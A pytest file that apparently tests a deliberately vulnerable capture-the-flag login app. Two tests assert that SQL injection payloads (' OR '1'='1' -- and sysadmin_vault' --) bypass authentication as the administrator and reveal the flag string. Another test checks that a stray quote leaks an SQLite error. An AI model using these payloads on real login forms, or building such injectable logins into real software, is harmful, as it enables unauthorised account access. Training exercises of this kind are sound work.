import pytest

def test_normal_valid_login(client):
    """Verifies that legitimate guest credentials authenticate properly."""
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': 'guest_viewer',
        'password': 'guest_pass_2026'
    }, follow_redirects=True)
    assert response.status_code == 200
    assert b"Welcome guest_viewer" in response.data
    assert b"Clearance Level 1" in response.data

def test_sqli_tautology_bypass(client):
    """
    Verifies that the intended SQL injection payload (' OR '1'='1' --)
    successfully bypasses authentication and logs in as the administrator (sysadmin_vault).
    """
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': "' OR '1'='1' --",
        'password': 'any_password'
    }, follow_redirects=True)
    assert response.status_code == 200
    # The first row in users table is sysadmin_vault
    assert b"Welcome sysadmin_vault" in response.data
    assert b"Clearance Level 5" in response.data
    # Should be redirected to the classified vault where the test flag is exposed
    assert b"CTF{t3st_fl4g_pr0v3n_2026}" in response.data

def test_sqli_comment_admin_bypass(client):
    """
    Verifies that targeting the administrator via comment injection
    (sysadmin_vault' --) logs into the administrative account.
    """
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': "sysadmin_vault' --",
        'password': 'wrong_password'
    }, follow_redirects=True)
    assert response.status_code == 200
    assert b"Welcome sysadmin_vault" in response.data
    assert b"CTF{t3st_fl4g_pr0v3n_2026}" in response.data

def test_invalid_credentials_rejected(client):
    """Verifies that non-existent username and wrong password fail authentication."""
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': 'unknown_user_123',
        'password': 'incorrect_password'
    }, follow_redirects=False)
    assert response.status_code == 200
    assert b"Access Denied: Invalid credentials" in response.data

def test_missing_username_field(client):
    """Verifies that omitting the username field yields a 400 Bad Request."""
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': '',
        'password': 'some_password'
    })
    assert response.status_code == 400
    assert b"Username field cannot be empty" in response.data

def test_missing_password_field(client):
    """Verifies that omitting the password field yields a 400 Bad Request."""
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': 'guest_viewer',
        'password': ''
    })
    assert response.status_code == 400
    assert b"Password field cannot be empty" in response.data

def test_database_syntax_error_handled_gracefully(client):
    """
    Verifies that broken SQL syntax (unbalanced quote) provides realistic CTF feedback
    without crashing the web server.
    """
    response = client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': "admin'",
        'password': 'password'
    })
    assert response.status_code == 200
    assert b"Database Syntax Fault" in response.data
    assert b"SQLite Error" in response.data

def test_low_clearance_cannot_view_flag(client):
    """
    Verifies that logging in as normal guest does NOT reveal the Level 5 secret flag.
    """
    client.post(client.application.config['LOGIN_ROUTE'], data={
        'username': 'guest_viewer',
        'password': 'guest_pass_2026'
    })
    vault_resp = client.get('/vault')
    assert vault_resp.status_code == 200
    assert b"Sector ARC-999 (Master Flag) Locked" in vault_resp.data
    assert b"CTF{t3st_fl4g_pr0v3n_2026}" not in vault_resp.data
